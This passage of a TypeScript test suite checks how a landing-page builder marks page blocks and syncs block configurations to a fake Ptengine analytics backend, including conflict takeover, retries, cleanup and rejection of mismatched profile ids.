/**
 * 落地页的区块标记、区块清单、Ptengine 区块配置（后台任务 lp_block_config）与信标的 ptengine.track（计划 docs/superpowers/plans/2026-11-22-ptengine-native.md Task 12；检查点 CP-4、CP-8）。
 * 假 Cloudflare（脚本 + 自定义主机名 + KV）+ 假 DNS 文件 + 假 Ptengine 后端（tests/helpers/fake-ptengine-backend.ts，含 LPO 区块配置三个接口）。sqlite 与 pg 都跑。
 * 双节点「做到一半节点死了」在 tests/landing-pages-blocks-cluster.test.ts（只在 pg）。
 */
process.env.ALLOW_PRIVATE_INTEGRATIONS = "true";
process.env.PRIVATE_INTEGRATION_HOSTS = "localhost,127.0.0.1";
process.env.INTEGRATION_TIMEOUT_MS = "5000";
delete process.env.PTENGINE_BLOCK_CONFIG_WRITE;
import test, { after } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { JSDOM } from "jsdom";

const tmp = mkdtempSync(join(tmpdir(), "kumi-lp-blocks-"));
const dnsFile = join(tmp, "dns.json");
writeFileSync(dnsFile, "{}");
const CF = { token: "lp-blk-token", accountId: "acc-lp-blk", namespace: "ns-lp-blk", zoneId: "zone-lp-blk", kvNamespace: "kv-lp-blk" };
const TARGET = "domains.kumi-lpblk.dev";
Object.assign(process.env, {
  CF_ACCOUNT_ID: CF.accountId,
  CF_API_TOKEN: CF.token,
  CF_PUBLISH_NAMESPACE: CF.namespace,
  CF_PUBLISH_URL_TEMPLATE: "https://{name}.apps.kumi-lpblk.dev/",
  CF_SAAS_ZONE_ID: CF.zoneId,
  CF_SAAS_CNAME_TARGET: TARGET,
  CF_EDGE_KV_NAMESPACE_ID: CF.kvNamespace,
  KUMI_FAKE_DNS_FILE: dnsFile,
  PTENGINE_TRACKING_JS_HOST: "https://js.ptengine.example",
});

const { startFakeCloudflare } = await import("./helpers/fake-cloudflare.ts");
const { startFakeBackend, handleUrl } = await import("./helpers/fake-ptengine-backend.ts");
const { setupTestDb, teardownTestDb, stopInflightRuns } = await import("./helpers/db.ts");
const { startApp } = await import("./helpers/scripted-model.ts");
const fake = await startFakeCloudflare({ ...CF, activateAfterMs: 3_600_000, hostnameMode: "auto" });
process.env.CF_API_BASE = fake.base;
const backend = await startFakeBackend();
process.env.PTENGINE_BACKEND_URL = backend.url;
await setupTestDb("lp-blocks");
await import("../server/assets/hooks");
const app = await startApp();
after(async () => {
  await stopInflightRuns();
  await app.close();
  await fake.close();
  await backend.close();
  await teardownTestDb();
  rmSync(tmp, { recursive: true, force: true });
});

const { repo } = await import("../server/db/data-source.ts");
const { Memberships, Domains, LandingPages, LandingPageVersions, LandingPageBlockConfigs, PtengineProfiles, Audit } = await import("../server/db/entities.ts");
const S = await import("../server/domains/service.ts");
const { registerDomainJobs } = await import("../server/domains/jobs.ts");
const { registerCodeRedeployJob } = await import("../server/landing-pages/code.ts");
const B = await import("../server/landing-pages/blocks.ts");
const { verifyValue } = await import("../server/domains/token.ts");
const { getBlobText } = await import("../server/blobs/store.ts");
const { createAsset, shareAsset } = await import("../server/assets/repo.ts");
const { encrypt } = await import("../server/store");
const { loadProfile } = await import("../server/integrations/ptengine/profiles.ts");
const { callInternalGraphql } = await import("../server/integrations/ptengine/proxy.ts");
const { SLPO_CONFIGS_QUERY, SLPO_CREATE_MUTATION, SLPO_SAVE_MUTATION, SLPO_DELETE_BLOCKS_MUTATION } = await import("../server/integrations/ptengine/client.ts");
const M = await import("../server/landing-pages/block-measure.ts");
const P = await import("../server/landing-pages/measure-probe.ts");
const { EVENT_NAME_PATTERN } = await import("../shared/forms/form.ts");
const { beaconScript } = await import("../server/landing-pages/compile.ts");
const { handoffSource } = await import("../server/plans/wireframe.ts");
const { core } = await import("../server/landing-pages/core.ts");
const { _setSchedulerClock, _tickSchedulerOnce } = await import("../server/engine/scheduler.ts");
const { _resetRateLimitsForTests } = await import("../server/cluster/ratelimit.ts");
const { pageScriptName } = await import("../shared/landing-pages/source.ts");
registerDomainJobs();
await registerCodeRedeployJob();
await (await import("../server/landing-pages/publish.ts")).registerScriptDownJob();
await (await import("../server/landing-pages/edge.ts")).registerAliasSweepJob();
await B.registerBlockConfigJob();

/** 测量替身：按 data-pt-block 在成品里出现的顺序，PC 每块 400px、手机每块 600px（顶上留 50px） */
let measureCalls = 0;
const fakeMeasure = async (input: { pageUrl: string; resources: { url: string; body: Uint8Array }[] }) => {
  measureCalls++;
  const index = input.resources.find((r) => r.url === new URL("index.html", input.pageUrl).toString())!;
  const ids = [...new TextDecoder().decode(index.body).matchAll(/data-pt-block="([^"]+)"/g)].map((m) => m[1]!);
  const at = (h: number) => ids.map((id, i) => ({ id, yStart: 50 + i * h, yEnd: 50 + (i + 1) * h }));
  return { PC: { width: 1440, height: 50 + ids.length * 400, stable: true, blocks: at(400) }, MOBILE: { width: 375, height: 50 + ids.length * 600, stable: true, blocks: at(600) } };
};
M._setBlockMeasurerForTests(fakeMeasure);

let T = Date.now();
_setSchedulerClock(() => T);
const ws = app.workspace;
const owner = (await repo(Memberships).findOneBy({ workspaceId: ws, role: "owner" }))!.userId;
const ctx = { workspaceId: ws, userId: owner, role: "owner" as const };

const setSwitch = (on: boolean) => {
  if (on) process.env.PTENGINE_BLOCK_CONFIG_WRITE = "on";
  else delete process.env.PTENGINE_BLOCK_CONFIG_WRITE;
};
const slpoCalls = () => backend.calls.filter((c) => /Slpo|PageAnalysisBE/.test(String(c.body?.query ?? "")));
const slpoWrites = () => backend.calls.filter((c) => /createSlpoConfig|updateSlpoConfig|deletePageAnalysisBE/.test(String(c.body?.query ?? "")));
async function drain(): Promise<void> {
  await _resetRateLimitsForTests("ptengine");
  for (let i = 0; i < 80 && (await _tickSchedulerOnce(T)) > 0; i++);
}

const dns: Record<string, unknown> = {};
function prove(host: string) {
  dns[`_kumi-verify.${host}`] = { txt: [verifyValue(ws, host)] };
  dns[host] = { cname: TARGET };
  writeFileSync(dnsFile, JSON.stringify(dns));
}
/** 添加并走到「已连接」（as：以别的成员添加） */
async function activeDomain(host: string, profileAssetId: string | null = null, as?: { cookie: string }): Promise<string> {
  const r = await app.request("/domains", "POST", { host, ...(profileAssetId ? { profileAssetId } : {}) }, as);
  assert.equal(r.status, 200, r.text);
  const id = r.body.id as string;
  prove(host);
  await S.runCheck(ws, id);
  fake.setHostname(host, { status: "active", sslStatus: "active" });
  await S.runCheck(ws, id);
  assert.equal((await repo(Domains).findOneBy({ id }))!.status, "active");
  return id;
}
let seq = 0;
/** 一个真实连着假后端的档案（导入账号 ops 看得到这个站点；凭证是假后端认的令牌） */
async function seedProfile(name: string): Promise<{ id: string; sid: string }> {
  const sid = `blk${String(++seq).padStart(4, "0")}${Math.random().toString(36).slice(2, 6)}`;
  backend.profiles.push({ sid, name, area: "JP", domain: "", primaryDomain: "", timeZone: "Asia/Tokyo" });
  backend.accounts.find((a) => a.aid === "aid-ops")!.profiles.push(sid);
  const nowSec = Math.floor(Date.now() / 1000);
  const token = backend.sign("aid-ops", nowSec, nowSec + 7 * 86400);
  const a = await createAsset(ctx, "ptengine_profile", name, { sid, area: "JP", status: "connected", domains: [] });
  const t = Date.now();
  await repo(PtengineProfiles).insert({
    id: a.id, workspaceId: ws, sid, area: "JP", accountId: "aid-ops", accountUid: "uid-ops", accountEmail: "ops@kumi.example", timeZone: "Asia/Tokyo",
    domains: "[]", status: "connected", statusReason: null, secret: encrypt(token), tokenVer: 1, tokenIssuedAt: t, tokenExpiresAt: t + 86_400_000,
    renewingUntil: null, importedBy: owner, importedAt: t, connectedBy: owner, connectedAt: t, updatedAt: t,
  });
  return { id: a.id, sid };
}

type Sec = { id: string; name?: string; heading?: string; cls?: string };
/** 一份 v4 源：顶层区块就是这几个 <section>（id 固定，便于比对） */
const source = (title: string, secs: Sec[]) =>
  `<!DOCTYPE html><html lang="zh-CN"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1"><meta name="lpx-format" content="4"><title>${title}</title>` +
  `<style type="text/tailwindcss" data-pt-id="theme">@theme { }</style></head><body data-pt-id="root">` +
  secs
    .map(
      (s) =>
        `<section data-pt-id="${s.id}"${s.name ? ` data-pt-name="${s.name}"` : ""}${s.cls ? ` class="${s.cls}"` : ""}><div data-pt-type="container" data-pt-id="${s.id}-c" class="min-h-[120px]">` +
        (s.heading ? `<h2 data-pt-type="text" data-pt-id="${s.id}-t" class="text-2xl">${s.heading}</h2>` : `<p data-pt-type="text" data-pt-id="${s.id}-t">${title}</p>`) +
        `</div></section>`,
    )
    .join("") +
  `</body></html>`;
async function newPage(name: string, secs: Sec[], as?: { cookie: string }): Promise<{ id: string }> {
  const r = await app.request("/landing-pages", "POST", { name }, as);
  assert.equal(r.status, 200, r.text);
  const s = await app.request(`/landing-pages/${r.body.id}/draft`, "PUT", { baseRev: r.body.draftRev, source: source(name, secs) }, as);
  assert.equal(s.status, 200, s.text);
  return { id: r.body.id as string };
}
async function editPage(id: string, name: string, secs: Sec[]): Promise<void> {
  const g = await app.request(`/landing-pages/${id}`);
  assert.equal(g.status, 200, g.text);
  const s = await app.request(`/landing-pages/${id}/draft`, "PUT", { baseRev: g.body.draftRev, source: source(name, secs) });
  assert.equal(s.status, 200, s.text);
}
const publish = (id: string, body: Record<string, unknown> = {}, as?: { cookie: string }) => app.request(`/landing-pages/${id}/publish`, "POST", body, as);
async function publishOk(id: string, body: Record<string, unknown> = {}, as?: { cookie: string }): Promise<any> {
  const r = await publish(id, body, as);
  assert.equal(r.status, 200, r.text);
  return r.body;
}
const siteHtml = (p: { id: string }) => fake.fetchApp(pageScriptName(p.id), "/")!.body;
const stateOf = async (pageId: string) => repo(LandingPageBlockConfigs).findOneBy({ pageId });
const blockAttrs = (html: string) => [...html.matchAll(/data-pt-block="([^"]+)"/g)].map((m) => m[1]);
/** 假后端里这个档案这个地址的区块配置（地址按 Ptengine 的规范化），按设备排 */
const configsOf = (sid: string, url: string) => [...backend.slpo.values()].filter((c) => c.profileId === sid && c.url === handleUrl(url)).sort((a, b) => a.deviceType.localeCompare(b.deviceType));
const blocksOf = (sid: string, url: string) => configsOf(sid, url).map((c) => [c.deviceType, c.blocks.map((b) => [b.name, b.yStart, b.yEnd, b.elements.map((e) => e.selector).join(",")])]);

const H = (name: string, y0: number, y1: number, id: string) => [name, y0, y1, `[data-pt-block="${id}"]`];
const auditsOf = async (pageId: string, action = "landing_page.block_config") => (await repo(Audit).find({ where: { workspaceId: ws, action, target: pageId } })).map((a: any) => JSON.parse(String(a.detail ?? "{}")));

test("top-level blocks get stable data-pt-block：顶层区块带 data-pt-block=<data-pt-id>，只穿过普通包裹层（与导入网页同一规则），改版稳定，成品只多这个属性，源不带", async () => {
  const prof = await seedProfile("区块甲站");
  const d = await activeDomain("lp.blocks-mark.com", prof.id);
  const p = await newPage("区块甲", [{ id: "hero", name: "首屏", heading: "标题" }, { id: "pain", heading: "痛点" }]);
  await publishOk(p.id, { domainId: d, path: "/a" });
  const html = siteHtml(p);
  assert.deepEqual(blockAttrs(html), ["hero", "pain"]);
  assert.match(html, /<section[^>]*data-pt-block="hero"/);
  // 成品只多这一个属性：去掉它之后与同一份源不标记直接导出的逐字一致
  const ver = (await repo(LandingPageVersions).findOneBy({ pageId: p.id, version: 1 }))!;
  const doc = core.parse(source("区块甲", [{ id: "hero", name: "首屏", heading: "标题" }, { id: "pain", heading: "痛点" }]));
  core.normalize(doc);
  assert.equal((await getBlobText(ws, ver.compiledSha!)).replace(/ data-pt-block="[^"]+"/g, ""), (await core.exportDocument(doc)).document);
  assert.ok(!String((await app.request(`/landing-pages/${p.id}`)).body.draft).includes("data-pt-block"), "源 / 编辑器不带");
  // 改版：中间插一块——原来的块 id 不变
  await editPage(p.id, "区块甲", [{ id: "hero", name: "首屏", heading: "新标题" }, { id: "offer", heading: "优惠" }, { id: "pain", heading: "痛点" }]);
  await publishOk(p.id);
  assert.deepEqual(blockAttrs(siteHtml(p)), ["hero", "offer", "pain"]);
  // 只有一个没样式的 section：穿过它与里面没样式的容器，容器里的几个子元素才是区块（M1）
  const q = await newPage("区块乙", [{ id: "solo" }]);
  await editPage(q.id, "区块乙", []);
  const one =
    `<!DOCTYPE html><html lang="zh-CN"><head><meta charset="utf-8"><meta name="lpx-format" content="4"><title>区块乙</title><style type="text/tailwindcss" data-pt-id="theme">@theme { }</style></head>` +
    `<body data-pt-id="root"><section data-pt-id="wrap"><div data-pt-type="container" data-pt-id="inner"><h2 data-pt-type="text" data-pt-id="b1">一</h2><p data-pt-type="text" data-pt-id="b2">二</p><div data-pt-type="container" data-pt-id="b3"><p data-pt-type="text" data-pt-id="b3t">三</p></div></div></section></body></html>`;
  const g = await app.request(`/landing-pages/${q.id}`);
  assert.equal((await app.request(`/landing-pages/${q.id}/draft`, "PUT", { baseRev: g.body.draftRev, source: one })).status, 200);
  const v1 = await app.request(`/landing-pages/${q.id}/versions`, "POST", {});
  assert.deepEqual(blockAttrs(await getBlobText(ws, (await repo(LandingPageVersions).findOneBy({ pageId: q.id, version: v1.body.version }))!.compiledSha!)), ["b1", "b2", "b3"]);
  // 外层有背景色就不穿过：它自己就是区块
  const g2 = await app.request(`/landing-pages/${q.id}`);
  assert.equal((await app.request(`/landing-pages/${q.id}/draft`, "PUT", { baseRev: g2.body.draftRev, source: one.replace('<section data-pt-id="wrap">', '<section data-pt-id="wrap" class="bg-[#ffeedd]">') })).status, 200);
  const v2 = await app.request(`/landing-pages/${q.id}/versions`, "POST", {});
  assert.deepEqual(blockAttrs(await getBlobText(ws, (await repo(LandingPageVersions).findOneBy({ pageId: q.id, version: v2.body.version }))!.compiledSha!)), ["wrap"]);
});

test("block list versioned in blob：版本行记区块清单（区块名、选择器、企划段落）的 sha；块名页内唯一；做成页面时按线框顺序记企划段落", async () => {
  const p = await newPage("清单页", [{ id: "hero", name: "首屏", heading: "标题" }, { id: "pain", heading: "痛点在这" }, { id: "cta" }, { id: "dup", name: "首屏" }]);
  const row = (await repo(LandingPages).findOneBy({ id: p.id }))!;
  const settings = JSON.parse(row.settings || "{}");
  settings.plan = { planAssetId: "plan_test", planRev: 1, act: "wireframe", at: 1, digest: "d1", sections: [{ block: "pain", name: "痛点段落" }, { block: "hero", name: "首屏段落" }, { block: "BAD ID", name: "x" }] };
  await repo(LandingPages).update({ id: p.id }, { settings: JSON.stringify(settings) });
  const v = await app.request(`/landing-pages/${p.id}/versions`, "POST", { note: "清单" });
  assert.equal(v.status, 200, v.text);
  const ver = (await repo(LandingPageVersions).findOneBy({ pageId: p.id, version: v.body.version }))!;
  const list = JSON.parse(await getBlobText(ws, ver.blocksSha!));
  assert.deepEqual(list, {
    v: 1,
    blocks: [
      { id: "hero", name: "首屏", selector: '[data-pt-block="hero"]', section: "首屏段落" },
      { id: "pain", name: "痛点段落", selector: '[data-pt-block="pain"]', section: "痛点段落" },
      { id: "cta", name: "#3", selector: '[data-pt-block="cta"]', section: null },
      { id: "dup", name: "首屏 (2)", selector: '[data-pt-block="dup"]', section: null },
    ],
  });
  assert.deepEqual(await B.versionBlocks(ver), list);
  const wf = handoffSource([
    { name: "首屏", html: `<section data-pt-type="section"><div data-pt-type="container"><h1 data-pt-type="text">A</h1></div></section>` },
    { name: "痛点", html: `<section data-pt-type="section"><div data-pt-type="container"><p data-pt-type="text">B</p></div></section>` },
  ]);
  const ids = [...wf.source.matchAll(/<section[^>]*data-pt-id="([^"]+)"/g)].map((m) => m[1]);
  assert.deepEqual(wf.sections, [{ block: ids[0], name: "首屏" }, { block: ids[1], name: "痛点" }]);
  assert.equal(await B.storeBlockList(ws, { v: 1, blocks: [] }), null);
});

test("switch off computes without write：开关关着只按区块清单算、存快照，不测坐标、不调 Ptengine；内部写被拒、不发出", async () => {
  setSwitch(false);
  const prof = await seedProfile("关开关站");
  const d = await activeDomain("lp.blocks-off.com", prof.id);
  const p = await newPage("关开关页", [{ id: "hero", name: "首屏", heading: "标题" }, { id: "pain", heading: "痛点" }]);
  backend.calls.length = 0;
  measureCalls = 0;
  const r = await publishOk(p.id, { domainId: d, path: "/off" });
  assert.deepEqual(Object.keys(r).sort(), ["domain", "host", "routes", "tracking", "url", "version"]);
  await drain();
  const st = (await stateOf(p.id))!;
  assert.equal(st.status, "computed");
  assert.equal(st.url, "https://lp.blocks-off.com/off/");
  assert.equal(st.requestedBy, owner);
  assert.deepEqual(JSON.parse(await getBlobText(ws, st.configSha)), {
    sid: prof.sid,
    url: "https://lp.blocks-off.com/off/",
    version: r.version,
    name: "关开关页",
    blocks: [
      { id: "hero", name: "首屏", selector: '[data-pt-block="hero"]' },
      { id: "pain", name: "痛点", selector: '[data-pt-block="pain"]' },
    ],
  });
  assert.equal(slpoCalls().length, 0, "开关关着不调 Ptengine");
  assert.equal(measureCalls, 0, "开关关着不起浏览器");
  const before = st.updatedAt;
  T += 1000;
  await B.queueBlockConfig(ctx, p.id);
  await drain();
  assert.equal((await stateOf(p.id))!.updatedAt, before, "同一份结论不重写");
  const lp = await loadProfile(ctx, prof.id, "edit");
  await assert.rejects(callInternalGraphql(ctx, lp, { query: SLPO_SAVE_MUTATION, variables: { input: { id: 1, name: "x", blocks: [] } } }), (e: any) => e.code === "ptengine_block_config_off");
  assert.equal(slpoCalls().length, 0);
});

test("switch on writes via adapter：量 PC 1440 / 手机 375 的坐标，以发布人身份写 page-analysis 区块配置（先只建索引再整份保存），written 真代表 page_block_config 有配置，审计", async () => {
  setSwitch(true);
  try {
    const prof = await seedProfile("写入站");
    const d = await activeDomain("lp.blocks-on.com", prof.id);
    const p = await newPage("写入页", [{ id: "hero", name: "首屏", heading: "标题" }, { id: "pain", heading: "痛点" }]);
    backend.calls.length = 0;
    backend.screenshotWrites = 0;
    const r = await publishOk(p.id, { domainId: d, path: "/on" });
    await drain();
    const st = (await stateOf(p.id))!;
    assert.equal(st.status, "written", JSON.stringify(st));
    assert.ok(st.writtenAt);
    const url = "https://lp.blocks-on.com/on/";
    assert.deepEqual(blocksOf(prof.sid, url), [
      ["MOBILE", [H("首屏", 50, 650, "hero"), H("痛点", 650, 1250, "pain")]],
      ["PC", [H("首屏", 50, 450, "hero"), H("痛点", 450, 850, "pain")]],
    ]);
    assert.ok(configsOf(prof.sid, url).every((c) => c.name === "写入页"));
    // 建配置时不带 blocks（带了 Ptengine 会去截图），查配置不带 blockScreenshot
    const creates = backend.calls.filter((c) => /createSlpoConfig/.test(c.body?.query ?? ""));
    assert.equal(creates.length, 2);
    assert.ok(creates.every((c) => c.body.variables.input.blocks === undefined && c.body.variables.input.blockScreenshot === undefined));
    assert.equal(backend.screenshotWrites, 0);
    assert.ok(slpoCalls().every((c) => c.headers.sid === prof.sid));
    const snap = JSON.parse(await getBlobText(ws, st.configSha));
    assert.deepEqual(snap.devices.PC.blocks.map((b: any) => [b.id, b.name, b.yStart, b.yEnd]), [["hero", "首屏", 50, 450], ["pain", "痛点", 450, 850]]);
    const a = await auditsOf(p.id);
    assert.equal(a.length, 1);
    assert.equal(a[0].result, "written");
    assert.equal(a[0].version, r.version);
  } finally {
    setSwitch(false);
  }
});

test("block config job idempotent and overwrites whole set：同一版再排不测不写；改版再发布整份覆盖同一份配置，不留旧区块", async () => {
  setSwitch(true);
  try {
    const prof = await seedProfile("覆盖站");
    const d = await activeDomain("lp.blocks-over.com", prof.id);
    const p = await newPage("覆盖页", [{ id: "hero", name: "首屏", heading: "标题" }, { id: "pain", heading: "痛点" }]);
    const v1 = await publishOk(p.id, { domainId: d, path: "/" });
    await drain();
    const url = "https://lp.blocks-over.com/";
    const ids = configsOf(prof.sid, url).map((c) => c.id);
    assert.equal(ids.length, 2);
    backend.calls.length = 0;
    measureCalls = 0;
    await publishOk(p.id, { version: v1.version });
    await B.queueBlockConfig(ctx, p.id);
    await drain();
    assert.equal(slpoCalls().length, 0);
    assert.equal(measureCalls, 0);
    // 改版：去掉「痛点」、加「优惠」→ 同一份配置整份换成新区块
    await editPage(p.id, "覆盖页", [{ id: "hero", name: "首屏", heading: "标题" }, { id: "offer", heading: "优惠" }]);
    const v2 = await publishOk(p.id);
    await drain();
    assert.deepEqual(configsOf(prof.sid, url).map((c) => c.id).sort(), [...ids].sort(), "没有新建配置");
    assert.deepEqual(blocksOf(prof.sid, url), [
      ["MOBILE", [H("首屏", 50, 650, "hero"), H("优惠", 650, 1250, "offer")]],
      ["PC", [H("首屏", 50, 450, "hero"), H("优惠", 450, 850, "offer")]],
    ]);
    assert.equal(backend.calls.filter((c) => /createSlpoConfig/.test(c.body?.query ?? "")).length, 0);
    // 再次发布另一版：仍是整份覆盖
    await editPage(p.id, "覆盖页", [{ id: "solo", name: "唯一", heading: "只剩一块" }, { id: "pain", heading: "痛点回来" }]);
    await publishOk(p.id);
    await drain();
    assert.deepEqual(blocksOf(prof.sid, url)[1], ["PC", [H("唯一", 50, 450, "solo"), H("痛点回来", 450, 850, "pain")]]);
    assert.ok((await stateOf(p.id))!.version > v2.version);
  } finally {
    setSwitch(false);
  }
});

test("conflict until explicit takeover：地址上已有别人配的区块 → conflict、一份都不写；接管要明确确认并审计，之后整份覆盖", async () => {
  setSwitch(true);
  try {
    const prof = await seedProfile("冲突站");
    const url = "https://lp.blocks-conflict.com/";
    // Ptengine 里已经有人给这个地址（写法不同、规范化后相同）配了区块
    backend.seedSlpo({ profileId: prof.sid, url: "http://www.lp.blocks-conflict.com", deviceType: "PC", name: "运营手配", blocks: [{ name: "Hero", yStart: 0, yEnd: 500, elements: [{ selector: ".hero", content: "Hero", bottom: 500 }] }] });
    const d = await activeDomain("lp.blocks-conflict.com", prof.id);
    const p = await newPage("冲突页", [{ id: "hero", name: "首屏", heading: "标题" }, { id: "pain", heading: "痛点" }]);
    backend.calls.length = 0;
    await publishOk(p.id, { domainId: d, path: "/" });
    await drain();
    assert.equal((await stateOf(p.id))!.status, "conflict");
    assert.equal(slpoWrites().length, 0, "冲突时不写");
    assert.deepEqual(blocksOf(prof.sid, url), [["PC", [["Hero", 0, 500, ".hero"]]]]);
    assert.equal((await auditsOf(p.id))[0].result, "conflict");
    // 再排一次也不写（等人决定）
    await B.queueBlockConfig(ctx, p.id);
    await drain();
    assert.equal(slpoWrites().length, 0);
    // 接管要明确确认
    assert.equal((await app.request(`/landing-pages/${p.id}/block-config/takeover`, "POST", {})).status, 400);
    const t = await app.request(`/landing-pages/${p.id}/block-config/takeover`, "POST", { confirm: true });
    assert.equal(t.status, 200, t.text);
    assert.equal((await auditsOf(p.id, "landing_page.block_config_takeover")).length, 1);
    await drain();
    const st = (await stateOf(p.id))!;
    assert.equal(st.status, "written");
    assert.equal(st.takeoverBy, null, "接管只算这一次：写成后清掉");
    assert.equal((await auditsOf(p.id, "landing_page.block_config_takeover"))[0].sid, prof.sid);
    assert.deepEqual(blocksOf(prof.sid, url), [
      ["MOBILE", [H("首屏", 50, 650, "hero"), H("痛点", 650, 1250, "pain")]],
      ["PC", [H("首屏", 50, 450, "hero"), H("痛点", 450, 850, "pain")]],
    ]);
    // 不在冲突时再点接管：原样返回
    assert.equal((await app.request(`/landing-pages/${p.id}/block-config/takeover`, "POST", { confirm: true })).body.status, "written");
    // 之后别人又在这份配置里加了区块：下次发布重新进 conflict（不沿用上次的接管）
    configsOf(prof.sid, url).find((c) => c.deviceType === "PC")!.blocks.push({ id: 88_888, name: "运营又加", yStart: 0, yEnd: 10, elements: [{ selector: ".ops", content: "运营又加", bottom: 10 }] });
    await editPage(p.id, "冲突页", [{ id: "hero", name: "首屏", heading: "改版" }, { id: "pain", heading: "痛点" }]);
    await publishOk(p.id);
    await drain();
    assert.equal((await stateOf(p.id))!.status, "conflict");
  } finally {
    setSwitch(false);
  }
});

test("transient errors retry without final state：Ptengine 暂时不通时抛出交给退避重试，不落 failed、不记审计；恢复后写成", async () => {
  setSwitch(true);
  try {
    const prof = await seedProfile("重试站");
    const d = await activeDomain("lp.blocks-retry.com", prof.id);
    const p = await newPage("重试页", [{ id: "hero", heading: "标题" }]);
    await publishOk(p.id, { domainId: d, path: "/" });
    backend.slpoFail = 1;
    await assert.rejects(B.runBlockConfig(ws, p.id, JSON.stringify({ by: owner })));
    assert.equal(await stateOf(p.id), null, "暂时性错误不落结论");
    assert.equal((await auditsOf(p.id)).length, 0, "暂时性错误不记审计");
    // updateSlpoConfig 回 false：Ptengine 把内部错误都吞成 false、分不出是否暂时——按连续失败计，第 3 次才落 failed
    backend.slpoSaveFalse = true;
    const s1 = await B.runBlockConfig(ws, p.id, JSON.stringify({ by: owner }));
    assert.equal(s1.status, "retry");
    assert.equal(s1.retry!.fails, 1);
    assert.equal(await stateOf(p.id), null);
    assert.equal((await B.runBlockConfig(ws, p.id, JSON.stringify({ by: owner, fails: 2 }))).status, "failed");
    assert.equal((await stateOf(p.id))!.reason, "SAVE_REJECTED");
    backend.slpoSaveFalse = false;
    assert.equal((await B.runBlockConfig(ws, p.id, JSON.stringify({ by: owner }))).status, "written");
    // 没有浏览器：failed measure_unavailable（不静默跳过）
    M._setBlockMeasurerForTests(async () => {
      throw new M.MeasureUnavailable("平台还没有开通执行服务");
    });
    await editPage(p.id, "重试页", [{ id: "hero", heading: "改了" }]);
    await publishOk(p.id);
    assert.equal((await B.runBlockConfig(ws, p.id, JSON.stringify({ by: owner }))).status, "failed");
    assert.equal((await stateOf(p.id))!.reason, "measure_unavailable");
  } finally {
    M._setBlockMeasurerForTests(fakeMeasure);
    backend.slpoFail = 0;
    backend.slpoSaveFalse = false;
    setSwitch(false);
  }
});

test("old target cleaned up：换地址、下线、彻底删除后，旧地址上 Kumi 写的区块被删掉（别人配的不动）；地址被别的 Kumi 页面接着用时不删", async () => {
  setSwitch(true);
  try {
    const prof = await seedProfile("清理站");
    const d = await activeDomain("lp.blocks-clean.com", prof.id);
    const p = await newPage("清理页", [{ id: "hero", heading: "标题" }]);
    await publishOk(p.id, { domainId: d, path: "/old" });
    await drain();
    const oldUrl = "https://lp.blocks-clean.com/old/";
    assert.equal(blocksOf(prof.sid, oldUrl).length, 2);
    // 换地址：新地址写上、旧地址的 Kumi 区块删掉
    const moved = await app.request(`/landing-pages/${p.id}/address`, "POST", { domainId: d, path: "/new" });
    assert.equal(moved.status, 200, moved.text);
    await drain();
    assert.deepEqual(blocksOf(prof.sid, oldUrl), [["MOBILE", []], ["PC", []]]);
    const newUrl = "https://lp.blocks-clean.com/new/";
    assert.equal((await stateOf(p.id))!.url, newUrl);
    assert.equal(blocksOf(prof.sid, newUrl)[1]![1].length, 1);
    // 别人在新地址的手机配置里加了一块：下线时只删 Kumi 写的
    const mob = configsOf(prof.sid, newUrl).find((c) => c.deviceType === "MOBILE")!;
    mob.blocks.push({ id: 77_777, name: "手配", yStart: 0, yEnd: 10, elements: [{ selector: ".x", content: "手配", bottom: 10 }] });
    assert.equal((await app.request(`/landing-pages/${p.id}/unpublish`, "POST", {})).status, 200);
    await drain();
    assert.equal(await stateOf(p.id), null);
    assert.deepEqual(blocksOf(prof.sid, newUrl), [["MOBILE", [["手配", 0, 10, ".x"]]], ["PC", []]]);
    assert.ok((await repo(Audit).count({ where: { workspaceId: ws, action: "landing_page.block_config_cleanup" } })) >= 2);
    // 彻底删除：写过的地址排清理
    const q = await newPage("删除页", [{ id: "hero", heading: "标题" }]);
    await publishOk(q.id, { domainId: d, path: "/gone" });
    await drain();
    const goneUrl = "https://lp.blocks-clean.com/gone/";
    assert.equal(blocksOf(prof.sid, goneUrl)[1]![1].length, 1);
    const { trashAsset, purgeAsset } = await import("../server/assets/repo.ts");
    await trashAsset(ctx, q.id);
    await purgeAsset(ctx, q.id);
    await drain();
    assert.deepEqual(blocksOf(prof.sid, goneUrl), [["MOBILE", []], ["PC", []]]);
  } finally {
    setSwitch(false);
  }
});

test("forged sid rejected：内部写 / 读的 sid 与档案不符被拒；正文只收区块配置字段；区块配置读不在代理白名单（带 blockScreenshot 有写副作用）；回来别的档案的配置时不写", async () => {
  setSwitch(true);
  try {
    const prof = await seedProfile("伪造站");
    const other = await seedProfile("别人的站");
    const lp = await loadProfile(ctx, prof.id, "edit");
    backend.calls.length = 0;
    const url = "https://lp.blocks-forged.com/";
    const create = (input: Record<string, unknown>) => callInternalGraphql(ctx, lp, { query: SLPO_CREATE_MUTATION, variables: { input } });
    await assert.rejects(create({ profileId: other.sid, url, deviceType: "PC", name: "x" }), (e: any) => e.code === "ptengine_sid_mismatch");
    await assert.rejects(callInternalGraphql(ctx, lp, { query: SLPO_CONFIGS_QUERY, variables: { where: [{ profileId: other.sid, url, deviceType: "PC" }] } }), (e: any) => e.code === "ptengine_sid_mismatch");
    // 内部读也不收 blockScreenshot
    await assert.rejects(callInternalGraphql(ctx, lp, { query: SLPO_CONFIGS_QUERY, variables: { where: [{ profileId: prof.sid, url, deviceType: "PC", blockScreenshot: { url, width: 1440 } }] } }), (e: any) => e.code === "ptengine_denied");
    // 建配置不收 blocks / blockScreenshot；保存只收区块字段与 Kumi 选择器；不收 elements
    await assert.rejects(create({ profileId: prof.sid, url, deviceType: "PC", name: "x", blocks: [] }), (e: any) => e.code === "ptengine_denied");
    const save = (input: Record<string, unknown>) => callInternalGraphql(ctx, lp, { query: SLPO_SAVE_MUTATION, variables: { input } });
    await assert.rejects(save({ id: 1, blocks: [], elements: [] }), (e: any) => e.code === "ptengine_denied");
    await assert.rejects(save({ id: 1, blocks: [{ name: "a", yStart: 0, yEnd: 10, elements: [{ selector: "body", content: "a", bottom: 10 }] }] }), (e: any) => e.code === "ptengine_denied");
    await assert.rejects(save({ id: 1, blocks: [{ name: "a", yStart: 10, yEnd: 5, elements: [{ selector: '[data-pt-block="ab"]', content: "a", bottom: 5 }] }] }), (e: any) => e.code === "ptengine_denied");
